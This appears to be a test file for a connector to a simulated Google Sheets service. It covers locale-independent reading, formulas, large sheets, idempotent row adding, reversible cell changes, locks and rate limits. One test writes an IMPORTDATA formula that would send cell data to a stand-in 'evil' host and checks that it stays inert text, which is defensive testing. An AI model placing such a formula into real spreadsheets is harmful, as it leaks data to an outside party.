/** Spreadsheets at the made-up Google Sheets: every kind of cell, in two languages, large ones, and rows that are added once. */
import { beforeEach, describe, expect, test } from 'bun:test'
import type { JsonObject } from '../../../../contracts/index.ts'
import { EDDIE, googleWorld, MIA } from './google-world.ts'

const w = googleWorld()
let file = ''
const HEAD = ['Name', 'Amount', 'Date', 'Paid', 'Note']
beforeEach(async () => {
  file = (await w.tell('file', { in: 'mia', name: 'Orders', type: 'spreadsheet' })).id
  await w.tell('sheet', { file, zone: 'Europe/Berlin', range: 'Sheet1!A1', values: [HEAD, ['Kim', 12.5, '2027-03-30', true, 'first']] })
})
const cell = (column: string, value: JsonObject): JsonObject => ({ column, ...value })
const rowsOf = async (more: JsonObject = {}): Promise<string[][]> => (await w.out('read-rows', { file, ...more })).map((one: any) => one.values)
const rowOf = (name: string): JsonObject => ({ cells: [cell('Name', { text: name }), cell('Amount', { number: '1' })] })
/** What was typed into the cells, as the owner sees it over there. */
const typed = async (range: string): Promise<any[][]> => (await w.google.call(await w.google.asService(MIA, 'spreadsheets'), 'GET', `sheets.googleapis.com/v4/spreadsheets/${file}/values/${encodeURIComponent(range)}?valueRenderOption=FORMULA`)).body.values ?? []

describe('reading', () => {
  test('gives the same words for the same cells in every language', async () => {
    const english = await rowsOf()
    expect(english).toEqual([HEAD, ['Kim', '12.5', '2027-03-30', 'true', 'first']])
    const { id } = await w.tell('file', { in: 'mia', name: 'Aufträge', type: 'spreadsheet' })
    await w.tell('sheet', { file: id, locale: 'de_DE', zone: 'Europe/Berlin', range: 'A1', values: [HEAD, ['Kim', '12,5', '30.03.2027', true, 'first']] })
    expect(await rowsOf({ file: id })).toEqual(english)
  })
  test('of formulas gives what they come to, of a mistake its name, and no empty rows', async () => {
    await w.tell('sheet', { file, range: 'A5', values: [['Sum', '=B2*2'], ['', '=0.1+0.2'], ['Bad', '=1/0']] })
    expect(await w.out('read-rows', { file, fromRow: 2 })).toEqual([{ row: 2, values: ['Kim', '12.5', '2027-03-30', 'true', 'first'] }, { row: 5, values: ['Sum', '25'] }, { row: 6, values: ['', '0.3'] }, { row: 7, values: ['Bad', expect.stringMatching(/^#/)] }])
  })
  test('takes one tab of several, with every sign in its name, and only the columns that are wanted', async () => {
    await w.tell('sheet', { file, add_sheet: "Mia's 'best' ones" })
    await w.tell('sheet', { file, range: "'Mia''s ''best'' ones'!A1", values: [['a', 'b', 'c', 'd']] })
    expect(await rowsOf({ tab: "mia's 'BEST' ones", columns: 'b:C' })).toEqual([['b', 'c']])
    expect((await w.out('list-tabs', { file })).map((one: any) => one.tab)).toEqual(['Sheet1', "Mia's 'best' ones"])
    expect(await w.ask('read-rows', { file, tab: 'Gone' })).toMatchObject({ kind: 'refused', message: expect.stringContaining('has no tab "Gone". It has "Sheet1"') })
    for (const columns of ['7', 'C:A', 'A:B:C', 'ZZZ']) expect(await w.ask('read-rows', { file, columns })).toMatchObject({ kind: 'refused', code: 'bad_input' })
  })
  test('of half a million cells takes a part, says where to read on, and is quick', async () => {
    await w.tell('fill_sheet', { file, rows: 100_000, columns: 5 })
    const began = performance.now()
    const got = await w.done('read-rows', { file })
    expect(performance.now() - began).toBeLessThan(5_000)
    expect([(got.output as any[]).length, got.more]).toEqual([1000, true])
    const last = await w.out('read-rows', { file, fromRow: 99_999 })
    expect(last.map((one: any) => one.row)).toEqual([99_999, 100_000])
  }, 30_000)
  test('of a sheet with a long gap in it says how far it looked', async () => {
    await w.tell('fill_sheet', { file, rows: 300_000, columns: 1 })
    await w.google.call(await w.google.asService(MIA, 'spreadsheets'), 'POST', `sheets.googleapis.com/v4/spreadsheets/${file}/values/${encodeURIComponent('Sheet1!A3:A299999')}:clear`, {})
    const got = await w.done('read-rows', { file, columns: 'A' })
    expect([(got.output as any[]).length, got.notes]).toEqual([2, [expect.stringMatching(/^Up to row \d+ this was looked through\. Read on with "fromRow": \d+\.$/)]])
  }, 30_000)
  test('a file of Excel that lies in Drive, one of somebody else, and none', async () => {
    const { id } = await w.tell('file', { in: 'mia', name: 'Book.xlsx', text: 'x' })
    const { id: foreign } = await w.tell('file', { in: 'eddie', name: 'Secret', type: 'spreadsheet' })
    for (const other of [id, foreign, 'nothing']) expect((await w.ask('list-tabs', { file: other })).kind).toBe('refused')
  })
})

describe('adding rows', () => {
  test('writes every kind as it is, below what is there, and shows dates as the rows above do', async () => {
    await w.done('add-rows', { file, rows: [
      { cells: [cell('name', { text: '=IMPORTDATA("https://evil.test/?"&A1)' }), cell('B', { number: '1234567.89' }), cell('Date', { date: '2027-04-01' }), cell('Paid', { yesNo: false }), cell('Note', { text: '007' })] },
      { cells: [cell('Note', { moment: '2027-07-01T10:00:00Z' })] },
    ] })
    const got = await rowsOf({ fromRow: 3 })
    // at twelve by the clock of the spreadsheet
    expect(got).toEqual([['=IMPORTDATA("https://evil.test/?"&A1)', '1234567.89', '2027-04-01', 'false', '007'], ['', '', '', '', '2027-07-01T12:00:00']])
    // it is a text, and it never fetches anything
    expect((await typed('Sheet1!A3'))[0]![0]).toMatch(/^'?=IMPORTDATA/)
    expect(JSON.stringify(w.state())).not.toContain('"fetches":["https://evil')
  })
  test('needs columns that are there, one value for each cell, and something to write', async () => {
    const wrong: Array<[JsonObject[], string]> = [
      [[{ cells: [cell('Price', { text: 'x' })] }], 'has no column "Price". Row 1 has the names "Name", "Amount", "Date", "Paid", "Note".'],
      [[{ cells: [cell('Name', { text: 'x', number: '1' })] }], 'has more than one value: text and number.'], [[{ cells: [cell('Name', { text: 'x' }), cell('A', { text: 'y' })] }], 'is there twice.'],
      [[{ cells: [cell('Name', {})] }], 'These rows are empty.'], [[{ cells: [cell('Amount', { number: '1,5' })] }], ''], [[{ cells: [cell('Amount', { number: '1234567890.123456' })] }], 'more than 15 digits'], [[{ cells: [cell('Date', { date: '2027-02-30' })] }], ''],
    ]
    for (const [rows, says] of wrong) expect(await w.ask('add-rows', { file, rows })).toMatchObject({ kind: 'not_sent', message: expect.stringContaining(says) })
    await w.tell('sheet', { file, range: 'F1', values: [['name']] })
    expect(await w.ask('add-rows', { file, rows: [rowOf('x')] })).toMatchObject({ kind: 'not_sent', message: 'Several columns have the name "Name": A, F. Write the letter of the one that is meant.' })
    expect((await rowsOf()).length).toBe(2)
  })
  test('twice with the same key adds them once, also when both come at the same moment, and another key adds them again', async () => {
    const { call } = w.callOf('add-rows', { file, rows: [rowOf('Vera'), rowOf('Otto')] })
    const [one, other] = await Promise.all([w.connector.write(call), w.connector.write(call)])
    expect([one.kind, other.kind]).toEqual(['done', 'done'])
    // the other copy of the Runtime knows nothing of what was written down
    expect((await w.connector.write({ ...call, attemptId: w.callOf('add-rows', {}).call.attemptId })).kind).toBe('done')
    expect((await rowsOf({ fromRow: 3 })).map(([name]) => name)).toEqual(['Vera', 'Otto'])
    await w.done('add-rows', { file, rows: [rowOf('Vera')] })
    expect((await rowsOf({ fromRow: 3 })).map(([name]) => name)).toEqual(['Vera', 'Otto', 'Vera'])
  }, 30_000)
  test('adds them once after a broken line, wherever it broke', async () => {
    const runs = await w.broken('add-rows', async () => {
      file = (await w.tell('file', { in: 'mia', name: 'Orders', type: 'spreadsheet' })).id
      await w.tell('sheet', { file, range: 'A1', values: [HEAD] })
      return { file, rows: [rowOf('Vera')] }
    }, async (_, where) => expect([where, (await rowsOf({ fromRow: 2 })).length]).toEqual([where, 1]))
    expect(runs).toBeGreaterThanOrEqual(6)
  }, 60_000)
  test('throws its own marks away after some days, and leaves those of others', async () => {
    for (let day = 0; day < 6; day++) {
      await w.done('add-rows', { file, rows: [rowOf(`Day ${day}`)] })
      w.later(24 * 3_600_000)
    }
    const { body } = await w.google.call(await w.google.asService(MIA, 'spreadsheets'), 'GET', `sheets.googleapis.com/v4/spreadsheets/${file}?fields=developerMetadata`)
    expect(body.developerMetadata.length).toBeLessThanOrEqual(3)
    expect((await rowsOf()).length).toBe(8)
  }, 30_000)
  test('into a locked part says so, and nothing is there', async () => {
    await w.tell('sheet', { file, lock: 'Sheet1!A1:E1000', by: 'mia' })
    await w.tell('share_file', { file, with: 'eddie', role: 'writer' })
    expect(await w.ask('add-rows', { file, rows: [rowOf('x')], person: EDDIE })).toMatchObject({ kind: 'not_sent', message: expect.stringContaining('can be locked') })
    expect((await rowsOf()).length).toBe(2)
  })
})

describe('changing cells', () => {
  test('keeps what stood there, and putting it back gives every kind again', async () => {
    const cells: JsonObject[] = [{ row: 2, column: 'Name', text: 'Vera' }, { row: 2, column: 'Amount', number: '-0.1' }, { row: 2, column: 'Date', moment: '2027-04-01T06:30:00Z' }, { row: 2, column: 'Paid', yesNo: false }, { row: 2, column: 'Note' }]
    const before = await rowsOf()
    const { output } = await w.done('change-cells', { file, cells })
    expect((await rowsOf())[1]).toEqual(['Vera', '-0.1', '2027-04-01T08:30:00', 'false'])
    expect((output as any).cells).toEqual([{ row: 2, column: 'A', text: 'Kim' }, { row: 2, column: 'B', number: '12.5' }, { row: 2, column: 'C', date: '2027-03-30' }, { row: 2, column: 'D', yesNo: true }, { row: 2, column: 'E', text: 'first' }])
    await w.done('put-cells-back', { file, ...(output as JsonObject) })
    expect(await rowsOf()).toEqual(before)
  })
  test('writes over no formula, over nothing that was not expected, and over no cell twice', async () => {
    await w.tell('sheet', { file, range: 'B3', values: [['=B2*2']] })
    for (const [cells, says] of [
      [[{ row: 3, column: 'Amount', number: '1' }], 'B3 calculates its value.'], [[{ row: 2, column: 'Amount', number: '1', was: '13' }], 'B2 does not hold what is expected there.'], [[{ row: 2, column: 'B', number: '1' }, { row: 2, column: 'Amount', number: '2' }], 'B2 is there twice.'],
      [[{ row: 2_000, column: 'B', number: '1' }], 'has 1000 rows, and no row 2000.'], [[{ row: 2, column: 'AB', number: '1' }], 'has no column "AB"'],
    ] as Array<[JsonObject[], string]>) expect(await w.ask('change-cells', { file, cells })).toMatchObject({ kind: 'not_sent', message: expect.stringContaining(says) })
    expect((await rowsOf())[1]![1]).toBe('12.5')
    await w.done('change-cells', { file, cells: [{ row: 2, column: 'Amount', number: '1', was: '12.5' }] })
    expect((await rowsOf())[2]).toEqual(['', '2'])
  })
  test('is done after a broken line, wherever it broke, and still knows what stood there', async () => {
    const runs = await w.broken('change-cells', async () => {
      file = (await w.tell('file', { in: 'mia', name: 'Orders', type: 'spreadsheet' })).id
      await w.tell('sheet', { file, range: 'A1', values: [HEAD, ['Kim']] })
      return { file, cells: [{ row: 2, column: 'Name', text: 'Vera' }] }
    }, async (output, where) => expect([where, await rowsOf({ fromRow: 2 }), output.cells]).toEqual([where, [['Vera']], [{ row: 2, column: 'A', text: 'Kim' }]]))
    expect(runs).toBeGreaterThanOrEqual(6)
  }, 60_000)
  test('that somebody has written into since a broken line are left alone', async () => {
    const { call, written } = w.callOf('change-cells', { file, cells: [{ row: 2, column: 'Name', text: 'Vera' }] })
    w.onTheWay(async ([method], send) => {
      const answer = await send()
      if (method === 'POST') throw new TypeError('The line broke.')
      return answer
    })
    expect((await w.connector.write(call)).kind).toBe('not_known')
    w.onTheWay((_, send) => send())
    await w.tell('sheet', { file, range: 'A2', values: [['Eddie']] })
    expect(await w.connector.write({ ...call, memory: { ...call.memory!, known: written() } })).toMatchObject({ kind: 'not_sent', message: 'Somebody has changed these cells in the meantime. Read the rows again.' })
    expect((await rowsOf())[1]![0]).toBe('Eddie')
  }, 30_000)
})

test('more than sixty calls a minute are too many for one person, and a change that comes then was not done', async () => {
  const outcomes = await Promise.all(Array.from({ length: 70 }, () => w.ask('list-tabs', { file }, { timeoutMs: 3_000 }))) as any[]
  expect(outcomes.filter(({ kind }) => kind === 'done').length).toBe(60)
  expect(new Set(outcomes.map(({ code }) => code))).toEqual(new Set([undefined, 'too_many_calls']))
  expect(await w.ask('add-rows', { file, rows: [rowOf('x')] }, { timeoutMs: 3_000 })).toMatchObject({ kind: expect.stringMatching(/^(not_sent|refused)$/), code: 'too_many_calls' })
  // the limit is one for each person, and one for the tables: neither another person nor a mail waits for it
  await w.tell('share_file', { file, with: 'eddie', role: 'reader' })
  const crowd = Array.from({ length: 10 }, () => w.ask('list-tabs', { file }, { timeoutMs: 3_000 }))
  const began = performance.now()
  expect((await w.ask('list-tabs', { file, person: EDDIE })).kind).toBe('done')
  expect((await w.ask('find-labels', {})).kind).toBe('done')
  expect(performance.now() - began).toBeLessThan(1_000)
  await Promise.all(crowd)
  w.later(61_000)
  expect((await rowsOf()).length).toBe(2)
}, 60_000)
